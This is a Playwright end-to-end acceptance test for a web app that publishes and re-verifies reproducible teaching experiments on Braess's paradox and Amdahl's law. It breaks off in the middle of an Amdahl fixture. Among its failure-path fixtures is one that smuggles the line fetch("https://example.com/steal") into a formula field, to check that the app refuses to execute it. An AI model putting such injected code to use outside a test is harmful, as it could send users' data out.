// 浏览器验收：甲发布 → 乙挑战并署名 → 丙在空白环境接手并发行第三代 → 第四个空白会话追溯三代；
// 四条失败路径；丁从空白创作 Amdahl 并在干净环境复算；教师复核台批量复验。
// 每个角色使用一个全新的 Chrome 用户配置目录（独立浏览器配置 = 干净环境），通过真实点击、下载和文件导入完成。
//
// 用法：node e2e/run.mjs [--update-samples] [--headed]
import { chromium } from 'playwright-core';
import fs from 'node:fs/promises';
import os from 'node:os';
import path from 'node:path';
import { fileURLToPath } from 'node:url';
import { createServer } from '../server.mjs';
import { readPackage, buildPackage } from '../public/core/pkg.js';
import { execute } from '../public/core/model.js';
import { makeChildVersion, makeRun, makeFinding, branchSpec } from '../public/core/records.js';
import { repack } from '../tests/helpers.mjs';

const ROOT = path.dirname(path.dirname(fileURLToPath(import.meta.url)));
const OUT = path.join(ROOT, 'acceptance', 'artifacts');
const SHOTS = path.join(OUT, 'shots');
const UPDATE_SAMPLES = process.argv.includes('--update-samples');
const HEADED = process.argv.includes('--headed');

const steps = [];
const pageErrors = [];
const ids = {};
const files = {};
let BASE = '';
let channel = 'chrome';
let profilesDir = '';

function record(role, step, expected, actual, pass) {
  steps.push({ role, step, expected: String(expected), actual: String(actual), pass: !!pass });
  console.log(`${pass ? '✔' : '✖'} [${role}] ${step} —— 期望：${expected}；实际：${actual}`);
}
const eq = (role, step, expected, actual) => record(role, step, expected, actual, String(expected) === String(actual));
function has(role, step, needle, text) {
  const t = String(text ?? '').replace(/\s+/g, ' ');
  const i = t.indexOf(needle);
  record(role, step, `包含“${needle}”`, i >= 0 ? `包含：“…${t.slice(Math.max(0, i - 20), i + needle.length + 30)}…”` : `不包含。实际文字：${t.slice(0, 160)}`, i >= 0);
}

async function openProfile(name) {
  const dir = path.join(profilesDir, name);
  const ctx = await chromium.launchPersistentContext(dir, {
    channel, headless: !HEADED, acceptDownloads: true, locale: 'zh-CN', viewport: { width: 1280, height: 900 },
  });
  const page = ctx.pages()[0] ?? (await ctx.newPage());
  page.setDefaultTimeout(20000);
  page.on('pageerror', (e) => pageErrors.push(`[${name}] ${e.message}`));
  page.on('console', (m) => { if (m.type() === 'error' && !/404/.test(m.text())) pageErrors.push(`[${name}] console: ${m.text()}`); });
  await page.goto(`${BASE}/#/`);
  await page.waitForSelector('[data-testid="new-blank"]');
  return { ctx, page, name };
}

async function goHome(page) {
  await page.goto('about:blank');
  await page.goto(`${BASE}/#/`);
  await page.waitForSelector('[data-testid="new-blank"]');
}
async function go(page, hash, selector) {
  await page.goto('about:blank');
  await page.goto(`${BASE}/${hash}`);
  await page.waitForSelector(selector);
}
async function expectBlank(role, page) {
  const empty = await page.locator('[data-testid="shelf-empty"]').count();
  eq(role, '干净环境：书架为空', 1, empty);
}
async function setName(page, name) {
  await page.click('[data-testid="identity"]');
  await page.fill('[data-testid="ask-input"]', name);
  await page.click('[data-testid="ask-ok"]');
  await page.waitForSelector(`#identity[data-name="${name}"]`);
}
async function importFile(page, file) {
  await goHome(page);
  await page.setInputFiles('[data-testid="import-file"]', file);
  const panel = page.locator('[data-testid="import-result"]').last();
  await panel.waitFor();
  return { status: await panel.getAttribute('data-status'), text: await panel.innerText() };
}
async function openImported(page) {
  await page.click('[data-testid="open-imported"]');
  await page.waitForSelector('[data-testid="version-id"]');
}
const versionId = async (page) => (await page.textContent('[data-testid="version-id"]')).trim();
const text = async (page, sel) => (await page.locator(sel).first().innerText()).replace(/\s+/g, ' ').trim();
const outRaw = (page, name) => page.getAttribute(`[data-testid="out-${name}"]`, 'data-raw');

async function recompute(page, values, captionNeedle) {
  for (const [name, value] of Object.entries(values)) await page.fill(`[data-testid="input-${name}"]`, String(value));
  await page.click('[data-testid="recompute"]');
  if (captionNeedle) {
    await page.waitForFunction((t) => {
      const cap = document.querySelector('[data-testid="results-table"] caption');
      return cap && cap.textContent.includes(t) && !document.querySelector('.results.stale');
    }, captionNeedle);
  }
}
async function waitVerdict(page, claimId, needle) {
  await page.waitForFunction(([id, t]) => document.querySelector(`[data-testid="verdict-${id}"]`)?.textContent.includes(t), [claimId, needle]);
}
const verdictCode = (page, id) => page.getAttribute(`[data-testid="judgment-${id}"]`, 'data-code');

async function exportHere(page, role) {
  const [download] = await Promise.all([page.waitForEvent('download'), page.click('[data-testid="export"]')]);
  const name = download.suggestedFilename();
  const dir = path.join(OUT, role);
  await fs.mkdir(dir, { recursive: true });
  const dest = path.join(dir, name);
  await download.saveAs(dest);
  await page.waitForSelector('[data-testid="export-panel"]');
  const shown = (await page.textContent('[data-testid="export-file"]')).trim();
  eq(role, '分享：界面给出的文件名与下载到的文件名一致', name, shown);
  has(role, '分享：界面给出收件人的打开方法', '导入作品文件', await text(page, '[data-testid="export-panel"]'));
  return dest;
}

async function verifyHere(page) {
  const before = await page.evaluate(() => document.querySelector('[data-testid="verify-panel"]')?.dataset.record ?? '');
  await page.click('[data-testid="verify"]');
  await page.waitForFunction((prev) => { const p = document.querySelector('[data-testid="verify-panel"]'); return p && p.dataset.record && p.dataset.record !== prev; }, before);
  const panel = page.locator('[data-testid="verify-panel"]');
  const status = await panel.getAttribute('data-status');
  const headline = (await page.textContent('[data-testid="verify-headline"]')).trim();
  const rows = await page.$$eval('[data-testid="verify-panel"] tbody tr[data-output]', (trs) => trs.map((tr) => ({
    target: tr.dataset.target, id: tr.dataset.targetId, output: tr.dataset.output, pass: tr.dataset.pass,
    rec: tr.querySelector('.rec').textContent, mine: tr.querySelector('.mine').textContent,
    tol: tr.querySelectorAll('.numcell')[3]?.textContent ?? '',
  })));
  return { status, headline, rows, panelText: await text(page, '[data-testid="verify-panel"]') };
}
const row = (v, id, output) => v.rows.find((r) => r.id === id && r.output === output) ?? {};
const shot = (page, name) => page.screenshot({ path: path.join(SHOTS, `${name}.png`), fullPage: true });

// ============================================================================
// 甲：发布交通实验
// ============================================================================
async function roleJia() {
  const R = '甲';
  let { ctx, page } = await openProfile('jia');
  await expectBlank(R, page);
  await setName(page, '甲');
  await page.click('[data-testid="new-template"]');
  await page.waitForSelector('[data-testid="no-errors"]');
  await page.click('[data-testid="run-baseline"]');
  await page.waitForSelector('[data-testid="baseline-check"]');
  eq(R, '创作器：基线与 4 个检查点在本机跑通', 'consistent', await page.getAttribute('[data-testid="baseline-check"]', 'data-status'));
  await page.fill('[data-field="meta.contribution"]', '依教材第 8 章的路网创作交通实验，登记来源、假设、公式和四个教学变体检查点，发行第一代。');
  await page.click('[data-testid="publish-version"]');
  await page.waitForSelector('[data-testid="version-id"]');
  ids.v1 = await versionId(page);
  record(R, '发行：得到稳定版本标识', 'lpv-＋16 位十六进制', ids.v1, /^lpv-[0-9a-f]{16}$/.test(ids.v1));
  eq(R, '发行版为第 1 代', '第 1 代', await text(page, '[data-testid="version-generation"]'));

  // 第一次打开：先看到问题与待开放的捷径
  has(R, '首屏：开场问题', '如果你能免费修这条路，大家会更快到家吗？', await text(page, '[data-testid="question"]'));
  eq(R, '首屏：捷径尚未开放（只有一张路网，另一张是问号）', 1, await page.locator('[data-testid="net-after-hidden"]').count());
  await shot(page, '01-甲-首屏-先猜');
  await page.click('[data-testid="guess-0"]');
  await page.waitForSelector('[data-testid="guess-feedback"]');
  await page.waitForSelector('[data-testid="net-after"]');
  eq(R, '基线 N=4000：T旧', '65', await outRaw(page, 'T旧'));
  eq(R, '基线 N=4000：T新', '80', await outRaw(page, 'T新'));
  eq(R, '基线 N=4000：Δ', '15', await outRaw(page, 'Δ'));
  has(R, '猜测反馈：读者猜“会更早到家”，实际更晚', '反而更晚到家', await text(page, '[data-testid="guess-feedback"]'));
  has(R, '路网图：标出改走的路径与拥堵路段', '拥堵就发生在 A→C 和 D→B 这两段', await text(page, '[data-testid="net-after"]'));
  await waitVerdict(page, 'C2', 'N = 4000');
  eq(R, '判定 C2（教材此例）：原样复现', 'reproduced', await verdictCode(page, 'C2'));
  eq(R, '判定 C1（Braess 存在性）：此处提供一例', 'witness', await verdictCode(page, 'C1'));

  // 从发行版点到教材定位与实际表达式
  has(R, '依据：C2 的原文定位', '图 8.2 图注，书页 232', await text(page, '[data-testid="locator-C2"]'));
  has(R, '依据：C2 随版本保存的原句短摘', 'the travel time at equilibrium is now 80 minutes', await text(page, '[data-testid="quote-C2"]'));
  has(R, '依据：来源 S2 的页码', '图 8.1（书页 230）、图 8.2（书页 232）', await text(page, '[data-testid="source-S2"]'));
  has(R, '依据：来源 S1 标为原始研究', '原始研究', await text(page, '[data-testid="source-S1"]'));
  has(R, '依据：来源 S3 标为教学变体', '教学变体', await text(page, '[data-testid="source-S3"]'));
  await page.click('[data-testid="results-table"] tr[data-output="T新"] button');
  await page.waitForSelector('[id="formula-T新"].flash');
  const fT = await text(page, '[data-testid="formula-T新"]');
  has(R, '算式：T新 的规范化定义', 'T新 = c新 + 0 + c新', fT);
  has(R, '算式：T新 本次实际代入', '40 + 0 + 40', fT);
  has(R, '算式：T新 依赖的假设标识', 'A1', fT);
  await shot(page, '02-甲-基线-65-80');

  files.A = await exportHere(page, '甲');

  // 草稿可改，已发行版本只读：修订产生带父版本的新一代，父版本不变
  await page.click('[data-testid="revise"]');
  await page.waitForSelector('[data-field="challenge.prompt"]');
  await page.fill('[data-field="challenge.prompt"]', '（修订版）你能找到让捷径真的帮到大家的车流量吗？再想想为什么。');
  await page.waitForSelector('[data-testid="no-errors"]');
  await page.click('[data-testid="run-baseline"]');
  await page.waitForSelector('[data-testid="baseline-check"][data-status="consistent"]');
  await page.fill('[data-field="meta.changeNote"]', '只改了挑战题的措辞。');
  await page.click('[data-testid="publish-version"]');
  await page.waitForFunction(() => document.querySelector('[data-testid="version-generation"]')?.textContent.includes('第 2 代'));
  ids.v1b = await versionId(page);
  record(R, '修订：产生新的版本标识（不同于第 1 代）', `≠ ${ids.v1}`, ids.v1b, ids.v1b !== ids.v1);
  has(R, '修订：新版本显示改动与父作品', '挑战题已改', await text(page, '[data-testid="branch-card"]'));
  await go(page, `#/v/${ids.v1}`, '[data-testid="challenge"]');
  has(R, '只读：第 1 代的挑战题保持原样', '你能找到一个车流量，让这条捷径真的帮到大家吗？', await text(page, '[data-testid="challenge"]'));

  // 关闭浏览器再重开，仍能从作品进入
  await ctx.close();
  ({ ctx, page } = await openProfile('jia'));
  eq(R, '关闭重开：书架仍有第 1 代入口', 1, await page.locator(`[data-testid="open-${ids.v1}"]`).count());
  await page.click(`[data-testid="open-${ids.v1}"]`);
  await page.waitForSelector('[data-testid="version-id"]');
  eq(R, '关闭重开：进入的是同一个版本', ids.v1, await versionId(page));
  eq(R, '关闭重开：T旧 仍为 65', '65', await outRaw(page, 'T旧'));
  eq(R, '关闭重开：T新 仍为 80', '80', await outRaw(page, 'T新'));
  record(R, '关闭重开：之前的运行记录还在', '≥ 1 条', `${await page.locator('[data-testid="runs-table"] tbody tr').count()} 条`, (await page.locator('[data-testid="runs-table"] tbody tr').count()) >= 1);
  await ctx.close();
}

// ============================================================================
// 乙：挑战并署名保存
// ============================================================================
async function roleYi() {
  const R = '乙';
  const { ctx, page } = await openProfile('yi');
  await expectBlank(R, page);
  await setName(page, '乙');
  const imp = await importFile(page, files.A);
  eq(R, '导入甲的文件：通过内容校验', 'ok', imp.status);
  await openImported(page);
  eq(R, '导入后打开的是甲的第 1 代', ids.v1, await versionId(page));
  await page.click('[data-testid="guess-skip"]');
  await page.waitForSelector('[data-testid="net-after"]');
  await recompute(page, { N: 2000 }, 'N = 2000');
  eq(R, 'N=2000：T旧', '55', await outRaw(page, 'T旧'));
  eq(R, 'N=2000：T新', '40', await outRaw(page, 'T新'));
  eq(R, 'N=2000：Δ', '-15', await outRaw(page, 'Δ'));
  await waitVerdict(page, 'C2', 'N = 2000');
  eq(R, '判定 C2（教材此例）：条件已改、方向反转（不是反驳教材）', 'changed-reversed', await verdictCode(page, 'C2'));
  const v2text = await text(page, '[data-testid="verdict-C2"]');
  has(R, 'C2 的表述：这次运行没有检验教材那句话', '这次运行没有检验这句话', v2text);
  has(R, 'C2 的表述：相对教材基线方向反转', '方向反转', v2text);
  eq(R, '判定 C1（存在性）：此处不成立但不构成否定', 'not-here', await verdictCode(page, 'C1'));

  // 另行署名提出全称猜想
  await page.click('[data-testid="conj-details"] summary');
  await page.fill('[data-testid="conj-text"]', '在此模型的整个可调域，加路总会严格变慢。');
  await page.selectOption('[data-testid="conj-quantifier"]', 'forall');
  await page.fill('[data-testid="conj-predicate"]', 'Δ > 0');
  await page.click('[data-testid="conj-add"]');
  await page.waitForSelector('[data-testid="judgment-C3"]');
  eq(R, '判定 C3（乙新提的全称猜想）：N=2000 是域内反例', 'counterexample', await verdictCode(page, 'C3'));
  has(R, 'C3 的表述', '域内反例', await text(page, '[data-testid="verdict-C3"]'));
  await shot(page, '03-乙-N2000-判定对准主张');

  await page.fill('[data-testid="pub-statement"]', '把车流降到 2000，捷径真的帮到了大家；“加路总会更慢”在这里不成立。');
  await page.fill('[data-testid="pub-explanation"]', '车少时两段会堵的路都很空，捷径让每个人省掉一段 45 分钟的固定路。');
  has(R, '发表前的自动观察句：写清主张、条件与观察', '在 N = 2000 辆 下，观察到', await text(page, '[data-testid="pub-observation"]'));
  await page.click('[data-testid="publish-finding"]');
  await page.waitForFunction(() => document.querySelector('[data-testid="version-generation"]')?.textContent.includes('第 2 代'));
  ids.v2 = await versionId(page);
  record(R, '发表：得到第 2 代版本标识', 'lpv-…（≠ 第 1 代）', ids.v2, /^lpv-[0-9a-f]{16}$/.test(ids.v2) && ids.v2 !== ids.v1);
  const branch = await text(page, '[data-testid="branch-card"]');
  has(R, '第 2 代首屏：乙提出的问题', '把车流降到 2000', branch);
  has(R, '第 2 代首屏：改过的条件', '从 4000 改为 2000', branch);
  has(R, '第 2 代首屏：父作品', '第 1 代 · 甲', branch);
  has(R, '第 2 代首屏：解释标为作者猜想', '作者猜想', branch);
  await shot(page, '04-乙-第2代-分支首屏');

  // 刷新后仍能找到发现
  await page.reload();
  await page.waitForSelector('[data-testid="finding"]');
  const finding = await text(page, '[data-testid="finding"]');
  has(R, '刷新后：发现仍在，含观察句', '在 N = 2000 辆 下，观察到', finding);
  await page.click('[data-testid="finding"] details summary');
  const judg = await text(page, '[data-testid="finding"] details');
  has(R, '保存的发现：对教材例子的表述', '条件已改 · 方向反转', judg);
  has(R, '保存的发现：对全称猜想的表述', '域内反例', judg);

  // 父版本仍保持 4000
  await go(page, `#/lineage/${ids.v2}`, '[data-testid="lineage"]');
  has(R, '版本线：父版本（第 1 代）基线仍是 4000', 'N = 4000', await text(page, '[data-testid="gen-baseline-1"]'));
  has(R, '版本线：第 2 代基线是 2000', 'N = 2000', await text(page, '[data-testid="gen-baseline-2"]'));
  await go(page, `#/diff/${ids.v1}/${ids.v2}`, '[data-testid="diff-table"]');
  const diff = await text(page, '[data-testid="diff-table"]');
  has(R, '两版本比较：参数', '4000 → 2000', diff);
  has(R, '两版本比较：主张范围新增 C3（读者猜想）', '新增主张 C3（对域内所有输入，读者猜想，乙）', diff);
  has(R, '两版本比较：程序没改', '公式与程序未改动', diff);
  has(R, '两版本比较：假设没改', '假设未改动', diff);

  // 只改显示名不能改写历史署名
  await setName(page, '乙改名');
  await go(page, `#/v/${ids.v2}`, '[data-testid="publisher-name"]');
  eq(R, '改显示名后：第 2 代的历史署名不变', '乙', await text(page, '[data-testid="publisher-name"]'));
  await setName(page, '乙');

  files.B = await exportHere(page, '乙');
  await ctx.close();
}

// ============================================================================
// 丙：只拿乙的文件，在空白环境接手
// ============================================================================
async function roleBing() {
  const R = '丙';
  const { ctx, page } = await openProfile('bing');
  await expectBlank(R, page);
  await setName(page, '丙');
  const imp = await importFile(page, files.B);
  eq(R, '只导入乙的文件：通过内容校验', 'ok', imp.status);
  has(R, '导入报告：读出两代署名', '第 1 代 甲 → 第 2 代 乙', imp.text);
  await openImported(page);
  eq(R, '打开的是乙的第 2 代', ids.v2, await versionId(page));
  const branch = await text(page, '[data-testid="branch-card"]');
  has(R, '先看到乙提出的问题', '把车流降到 2000', branch);
  has(R, '先看到改过的条件', '从 4000 改为 2000', branch);
  has(R, '先看到父作品（甲的第 1 代）', '第 1 代 · 甲', branch);
  has(R, '乙的结果标为发行者记录', '发行者记录', branch);
  has(R, '来历提示：尚未经本机复验', '尚未经本机复验', await text(page, '[data-testid="origin"]'));
  const credits = await text(page, '[data-testid="credits"]');
  has(R, '署名表：原论文作者', 'Dietrich Braess', credits);
  has(R, '署名表：作品作者甲', '作品作者 甲（自填）', credits);
  has(R, '署名表：分支作者乙及其贡献', '分支作者 乙（自填） 把 总车流（N）从 4000 改为 2000 辆', credits);

  const v = await verifyHere(page);
  eq(R, '独立重跑第 2 代：整体状态', 'consistent', v.status);
  eq(R, '独立重跑：基线 T旧 发行者记录', '55', row(v, 'baseline', 'T旧').rec);
  eq(R, '独立重跑：基线 T旧 我刚刚算得', '55', row(v, 'baseline', 'T旧').mine);
  eq(R, '独立重跑：基线 T新 发行者记录', '40', row(v, 'baseline', 'T新').rec);
  eq(R, '独立重跑：基线 T新 我刚刚算得', '40', row(v, 'baseline', 'T新').mine);
  eq(R, '独立重跑：登记容差', '1e-9', row(v, 'baseline', 'T新').tol);
  await shot(page, '05-丙-独立重跑-发行者记录对我刚刚算得');

  await page.click('[data-testid="branch-continue"]');
  await recompute(page, { N: 3000 }, 'N = 3000');
  eq(R, 'N=3000：T旧', '60', await outRaw(page, 'T旧'));
  eq(R, 'N=3000：T新', '60', await outRaw(page, 'T新'));
  eq(R, 'N=3000：Δ', '0', await outRaw(page, 'Δ'));
  await waitVerdict(page, 'C2', 'N = 3000');
  eq(R, '判定 C2：条件已改、恰好持平', 'changed-tie', await verdictCode(page, 'C2'));
  eq(R, '判定 C3（乙的全称猜想）：持平也是域内反例', 'counterexample', await verdictCode(page, 'C3'));

  // 要说"整个给定域的分界"，附完整枚举
  await page.click('[data-testid="enumerate"]');
  await page.waitForSelector('[data-testid="enum-summary"]');
  const en = await text(page, '[data-testid="enum-summary"]');
  has(R, '完整枚举：40 个点', '共 40 个点', en);
  has(R, '完整枚举：N < 3000 加路更快', 'N = 100…2900：加路后更快（29 点）', en);
  has(R, '完整枚举：N = 3000 持平', 'N = 3000：恰好持平（1 点）', en);
  has(R, '完整枚举：N > 3000 加路更慢', 'N = 3100…4000：加路后更慢（10 点）', en);
  await page.check('[data-testid="pub-type-domain"]');
  await page.fill('[data-testid="pub-statement"]', '我找到了捷径从有益变成有害的分界：N = 3000 时恰好持平。');
  has(R, '全域结论的观察句带完整枚举', '完整枚举定义域', await text(page, '[data-testid="pub-observation"]'));
  await page.click('[data-testid="publish-finding"]');
  await page.waitForFunction(() => document.querySelector('[data-testid="version-generation"]')?.textContent.includes('第 3 代'));
  ids.v3 = await versionId(page);
  record(R, '署名发行第 3 代', 'lpv-…（与前两代都不同）', ids.v3, /^lpv-[0-9a-f]{16}$/.test(ids.v3) && ![ids.v1, ids.v2].includes(ids.v3));
  eq(R, '第 3 代署名', '丙', await text(page, '[data-testid="publisher-name"]'));
  has(R, '第 3 代作品线：三代署名', '第 1 代 · 甲 → 第 2 代 · 乙 → 第 3 代 · 丙', await text(page, '[data-testid="lineage-chips"]'));
  await shot(page, '06-丙-第3代');
  files.C = await exportHere(page, '丙');
  await ctx.close();
}

// ============================================================================
// 戊：把第三代导入另一个空白会话，三代关系可追溯
// ============================================================================
async function roleWu() {
  const R = '戊（第四个空白会话）';
  const { ctx, page } = await openProfile('wu');
  await expectBlank(R, page);
  await setName(page, '戊');
  const imp = await importFile(page, files.C);
  eq(R, '导入丙的文件：通过内容校验', 'ok', imp.status);
  has(R, '导入报告：三代署名', '第 1 代 甲 → 第 2 代 乙 → 第 3 代 丙', imp.text);
  await openImported(page);
  eq(R, '打开的是丙的第 3 代', ids.v3, await versionId(page));
  await go(page, `#/lineage/${ids.v3}`, '[data-testid="lineage"]');
  for (const [gen, name, id, base] of [[1, '甲', ids.v1, 'N = 4000'], [2, '乙', ids.v2, 'N = 2000'], [3, '丙', ids.v3, 'N = 3000']]) {
    eq(R, `版本线第 ${gen} 代：署名`, name, await text(page, `[data-testid="gen-name-${gen}"]`));
    eq(R, `版本线第 ${gen} 代：版本标识与发行端一致`, id, await text(page, `[data-testid="gen-id-${gen}"]`));
    has(R, `版本线第 ${gen} 代：基线条件`, base, await text(page, `[data-testid="gen-baseline-${gen}"]`));
  }
  await shot(page, '07-戊-三代版本线');
  await go(page, `#/v/${ids.v3}`, '[data-testid="credits"]');
  const credits = await text(page, '[data-testid="credits"]');
  has(R, '署名表：甲的贡献可读', '作品作者 甲（自填） 依教材第 8 章的路网创作交通实验', credits);
  has(R, '署名表：乙的贡献可读', '分支作者 乙（自填）', credits);
  has(R, '署名表：丙的贡献可读', '分支作者 丙（自填） 把 总车流（N）从 2000 改为 3000 辆', credits);
  has(R, '署名表：丙对第 2 代的复验记录随包带来', '复验者 丙（自填） 独立重跑第 2 代：复验一致', credits);
  const v = await verifyHere(page);
  eq(R, '独立重跑第 3 代：整体状态', 'consistent', v.status);
  eq(R, '独立重跑第 3 代：基线 T旧 记录/重算', '60/60', `${row(v, 'baseline', 'T旧').rec}/${row(v, 'baseline', 'T旧').mine}`);
  eq(R, '独立重跑第 3 代：基线 T新 记录/重算', '60/60', `${row(v, 'baseline', 'T新').rec}/${row(v, 'baseline', 'T新').mine}`);
  await go(page, `#/v/${ids.v2}`, '[data-testid="verify"]');
  const v2 = await verifyHere(page);
  eq(R, '独立重跑第 2 代（含丙做在其上的完整枚举）：整体状态', 'consistent', v2.status);
  has(R, '第 2 代上丙的 40 个枚举点逐点复算', '共 40 个：40 个一致，0 个不一致', v2.panelText);
  await go(page, `#/v/${ids.v1}`, '[data-testid="verify"]');
  const v1 = await verifyHere(page);
  eq(R, '独立重跑第 1 代（含乙留下的历史运行）：整体状态', 'consistent', v1.status);
  record(R, '第 1 代：随包带来的历史运行被逐条重算', '≥ 1 条历史运行', `${new Set(v1.rows.filter((r) => r.target === 'run').map((r) => r.id)).size} 条`, v1.rows.some((r) => r.target === 'run'));
  await ctx.close();
}

// ============================================================================
// 会误导读者的输入或记录
// ============================================================================
async function roleInspector() {
  const R = '检查员（失败路径）';
  const textA = await fs.readFile(files.A, 'utf8');
  const pkgA = JSON.parse(textA);
  const dir = path.join(OUT, '失败路径样本');
  await fs.mkdir(dir, { recursive: true });
  const damaged = path.join(dir, '损坏的快照.lpaper.json');
  const damagedText = textA.replace('"baseline": 4000', '"baseline": 4100');
  if (damagedText === textA) throw new Error('未能制造损坏样本');
  await fs.writeFile(damaged, damagedText);
  const future = path.join(dir, '未知运行器版本.lpaper.json');
  await fs.writeFile(future, JSON.stringify(await repack(pkgA, (rec) => { rec.body.spec.runner = { language: 'lp-expr', version: 99 }; }), null, 1));
  const wrong = path.join(dir, '历史结果被记错.lpaper.json');
  await fs.writeFile(wrong, JSON.stringify(await repack(pkgA, (rec) => { rec.body.spec.baseline.expected['T新'] = 70; rec.body.spec.baseline.expectedText['T新'] = '70'; }), null, 1));
  const evil = path.join(dir, '夹带任意代码的公式.lpaper.json');
  await fs.writeFile(evil, JSON.stringify(await repack(pkgA, (rec) => { rec.body.spec.outputs[0].expr = 'fetch("https://example.com/steal")'; }), null, 1));
  files.fixtures = { damaged, future, wrong, evil };

  const { ctx, page } = await openProfile('inspector');
  await expectBlank(R, page);
  await setName(page, '检查员');

  // 1. 输入 8000
  await importFile(page, files.A);
  await openImported(page);
  await page.click('[data-testid="guess-skip"]');
  await page.waitForSelector('[data-testid="net-after"]');
  await page.fill('[data-testid="input-N"]', '8000');
  await page.click('[data-testid="recompute"]');
  await page.waitForSelector('[data-testid="domain-error"]');
  const dom = await text(page, '[data-testid="domain-error"]');
  has(R, '输入 8000：说明超出定义域', 'N = 8000 超出定义域', dom);
  has(R, '输入 8000：显示允许范围', '100、200、…、4000 辆（步长 100，共 40 个取值）', dom);
  eq(R, '输入 8000：不显示任何结果数值', 0, await page.locator('[data-testid="out-T新"]').count());
  await waitVerdict(page, 'C2', '已停止判定');
  eq(R, '输入 8000：对 C2 停止判定', 'out-of-domain', await verdictCode(page, 'C2'));
  eq(R, '输入 8000：对 C1 停止判定', 'out-of-domain', await verdictCode(page, 'C1'));
  await shot(page, '08-失败路径-输入8000');

  // 2. 损坏的快照
  const d = await importFile(page, damaged);
  eq(R, '损坏的快照：导入状态', 'integrity-failed', d.status);
  has(R, '损坏的快照：说明原因', '内容与摘要不符', d.text);
  has(R, '损坏的快照：什么都没导入', '未导入任何内容', d.text);
  eq(R, '损坏的快照：书架上没有多出作品', 1, await page.locator('[data-testid="work"]').count());
  await shot(page, '09-失败路径-损坏的快照');

  // 3. 未知运行器版本
  const f = await importFile(page, future);
  eq(R, '未知运行器版本：文件自洽，可导入阅读', 'ok', f.status);
  has(R, '未知运行器版本：导入时即说明不能运行', 'lp-expr v99 不受支持', f.text);
  await openImported(page);
  has(R, '未知运行器版本：页面顶部说明', '在本机不能运行或复验', await text(page, '[data-testid="not-runnable-banner"]'));
  const fv = await verifyHere(page);
  eq(R, '未知运行器版本：独立重跑的状态', 'unsupported-runner', fv.status);
  eq(R, '未知运行器版本：复验标题', '运行器版本不支持', fv.headline.replace('独立重跑结果：', ''));
  eq(R, '未知运行器版本：没有算出任何数值', 0, fv.rows.length);

  // 4. 格式正确、历史结果被故意记错
  const w = await importFile(page, wrong);
  eq(R, '记错的历史结果：文件自洽，通过内容校验', 'ok', w.status);
  await openImported(page);
  const wid = await versionId(page);
  await page.click('[data-testid="guess-skip"]');
  await page.waitForSelector('[data-testid="net-after"]');
  record(R, '记错的历史结果：它是另一个版本标识（内容不同）', `≠ ${ids.v1}`, wid, wid !== ids.v1);
  const wv = await verifyHere(page);
  eq(R, '记错的历史结果：独立重跑的状态', 'mismatch', wv.status);
  eq(R, '记错的历史结果：复验标题', '基线复验不一致', wv.headline.replace('独立重跑结果：', ''));
  eq(R, '记错的历史结果：T新 发行者记录', '70', row(wv, 'baseline', 'T新').rec);
  eq(R, '记错的历史结果：T新 我刚刚算得', '80', row(wv, 'baseline', 'T新').mine);
  eq(R, '记错的历史结果：T新 这一项判为不一致', 'false', row(wv, 'baseline', 'T新').pass);
  eq(R, '记错的历史结果：T旧 两组数值一致', '65/65/true', `${row(wv, 'baseline', 'T旧').rec}/${row(wv, 'baseline', 'T旧').mine}/${row(wv, 'baseline', 'T旧').pass}`);
  has(R, '记错的历史结果：不沿用旧的成功标记', '发行者原来的“成功”标记不被沿用', wv.panelText);
  has(R, '记错的历史结果：页面顶部以本机复验为准', '复验不一致', await text(page, '[data-testid="origin"]'));
  await shot(page, '10-失败路径-历史结果被记错');
  const wv2 = await verifyHere(page);
  eq(R, '再试一次：仍不一致', 'mismatch', wv2.status);
  eq(R, '再试一次：失败记录保留，共两条复验记录', 2, await page.locator('[data-testid="verification"][data-status="mismatch"]').count());

  // 5. 夹带任意代码的"公式"
  const e = await importFile(page, evil);
  eq(R, '夹带代码的公式：文件自洽，可导入阅读', 'ok', e.status);
  has(R, '夹带代码的公式：导入时即说明无法执行', '作品内容无法执行', e.text);
  await openImported(page);
  const ev = await verifyHere(page);
  eq(R, '夹带代码的公式：独立重跑的状态', 'exec-error', ev.status);
  await ctx.close();
}

// ============================================================================
// 丁：从空白创作 Amdahl 实验
// ============================================================================
const AMDAHL = {
  title: '给程序加八个核，能快八倍吗？',
  question: '给程序加八个核，它能快八倍吗？',
  intro: '把一个程序的工作分成两部分：必须排队做的串行部分，和可以分给多个处理器同时做的并行部分。',
  sources: [
    {
      kind: 'original-research', year: '1967',
      title: 'Validity of the single processor approach to achieving large scale computing capabilities',
      authors: 'Gene M. Amdahl', url: 'https://doi.org/10.1145/1465482.1465560',
      locator: 'AFIPS Spring Joint Computer Conference 1967 论文集，第 483–485 页',
      excerpt: '',
      excerptNote: '本作品没有携带原句：创作时未能核对原文。原论文是定性论证，没有写出下面的公式；请经链接查阅。',
    },
    {
      kind: 'worked-example', year: '在线教程，2026-11 访问',
      title: 'Introduction to Parallel Computing Tutorial',
      authors: 'Lawrence Livermore National Laboratory（LLNL）', url: 'https://hpc.llnl.gov/documentation/tutorials/introduction-parallel-computing-tutorial',
      locator: '“Amdahl\'s Law” 小节（Potential Benefits, Limits and Costs of Parallel Programming）',
      excerpt: 'can be incorporated by dividing the parallel portion by N',
      excerptNote: '教程给出的理想化公式是 speedup = 1 / (P/N + S)，P 为并行比例、N 为处理器数、S 为串行比例。本作品把 S 记作 s、N 记作 p、P 记作 1 − s。',
    },
  ],
  assumptions: [
    '固定工作量：处理器变多时，程序要做的总工作量不变。',
    '并行部分理想均分：可并行的部分被 p 个处理器平均分担，耗时变为原来的 1/p。',
    '额外开销为零：不计通信、同步、调度等任何并行开销。',
  ],
  parameters: [
    { name: 's', label: '串行比例', unit: '', kind: 'real', min: '0', max: '1', step: '', baseline: '0', note: '程序中必须串行执行的部分所占的比例。' },
    { name: 'p', label: '处理器数', unit: '个', kind: 'integer', min: '1', max: '64', step: '', baseline: '8', note: '' },
  ],
  output: { name: 'S', label: '加速比', unit: '倍', expr: '1 / (s + (1 - s)/p)', note: '单处理器耗时记为 1；串行部分耗时 s，并行部分耗时 (1 − s)/p。' },
  claims: [
    {
      text: '按理想化公式，如果程序完全可并行（s = 0），8 个处理器正好快 8 倍。', quantifier: 'instance', provenance: 'adapter',
      predicate: 'S == 8', author: '丁（依 LLNL 教程公式推出）', scope: '只说这一例：s = 0，p = 8。', sourceIndex: 1, locator: '“Amdahl\'s Law” 小节的公式', quote: '',
      at: { s: '0', p: '8' }, expected: { S: '8' },
    },
    {
      text: '只要有串行部分（s > 0），无论加多少处理器，加速比都不会超过 1/s。', quantifier: 'forall', provenance: 'adapter',
